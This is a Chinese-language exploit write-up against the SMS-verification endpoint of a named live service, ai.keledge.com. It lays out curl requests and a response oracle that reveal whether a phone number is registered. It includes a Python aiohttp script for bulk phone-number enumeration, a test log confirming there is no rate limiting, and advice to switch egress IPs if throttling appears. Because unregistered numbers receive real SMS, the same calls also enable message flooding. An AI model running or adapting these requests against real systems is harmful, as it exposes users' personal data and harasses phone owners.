# 可知AI伴读 ai.keledge.com /api/v1/auth/sms/send 手机号注册状态枚举 + 无频率限制

## 前置条件
- 目标端点：https://ai.keledge.com/api/v1/auth/sms/send
- 无需任何登录态、Cookie、签名、Token
- 请求体为 JSON，Content-Type: application/json
- 字段：
  - account：11 位手机号
  - type：1 = 登录/注册短信；2 = resetPassword（找回密码）短信；type 有 ge=1 校验（type=0 报 greater_than_equal 错误）

## 请求模板（curl）
```bash
# type=1 探测注册态
curl -sk 'https://ai.keledge.com/api/v1/auth/sms/send' \
  -H 'Content-Type: application/json' \
  -d '{"account":"13800138000","type":1}'

# type=2 反向探测未注册
curl -sk 'https://ai.keledge.com/api/v1/auth/sms/send' \
  -H 'Content-Type: application/json' \
  -d '{"account":"19999999999","type":2}'
```

## 判据（双向 oracle）
| 场景 | 请求 | 响应 |
|------|------|------|
| 已注册手机号 | type=1 | HTTP 200 `{"code":4001,"message":"该手机已注册","data":null}` |
| 未注册手机号 | type=1 | HTTP 200 `{"code":0,"message":"验证码发送成功","data":null}` |
| 未注册手机号 | type=2 | HTTP 200 `{"code":4001,"message":"该手机未注册","data":null}` |
| 非法 type | type=0 | 校验错误（greater_than_equal） |

即：type=1 返回「该手机已注册」= 已注册；返回「验证码发送成功」= 未注册。type=2 返回「该手机未注册」反向印证未注册。两向交叉即构成完整枚举判据。

## 批量枚举脚本（Python aiohttp）
```python
import asyncio, aiohttp

URL = "https://ai.keledge.com/api/v1/auth/sms/send"
HEADERS = {"Content-Type": "application/json"}

async def probe(sess, phone):
    try:
        async with sess.post(URL, json={"account": phone, "type": 1}, headers=HEADERS, ssl=False) as r:
            body = await r.json(content_type=None)
            msg = body.get("message", "")
            if body.get("code") == 4001 and "已注册" in msg:
                return phone, "REGISTERED"
            elif body.get("code") == 0:
                return phone, "NOT_REGISTERED"
            return phone, f"OTHER:{body}"
    except Exception as e:
        return phone, f"ERR:{e}"

async def main(phones):
    async with aiohttp.ClientSession() as sess:
        for p in phones:
            print(await probe(sess, p))
            await asyncio.sleep(0.2)   # 实测无频率限制，可调小；留间隔防连接层风控

if __name__ == "__main__":
    phones = [f"1380013{i:04d}" for i in range(20)]  # 换成目标号段
    asyncio.run(main(phones))
```

## 验证记录（2026-11-11 任务 task#9）
- 已注册号 13800138000 type=1 → `{"code":4001,"message":"该手机已注册","data":null}`
- 未注册号 19999999999 type=1 → `{"code":0,"message":"验证码发送成功","data":null}`
- 未注册号 19999999999 type=2 → `{"code":4001,"message":"该手机未注册","data":null}`
- 连续 15 个不同手机号（13800138001~13800138015）type=1 请求全部即时 200，无 429/限流/冷却
- 同一手机号连发 5 次 type=2 无频率限制
- type=0 返回 greater_than_equal 校验错误（证明 type 有 ge=1 约束）

## 失败常见原因
1. type 用 0 → 被 greater_than_equal 校验拦下，改 1 或 2。
2. account 格式不合法（非 11 位）→ 参数校验错误。
3. 若后续出现 429/限流：说明服务端已补频控，「无频率限制」结论失效；降速 / 换出口 IP 继续，枚举 oracle 本身仍可用。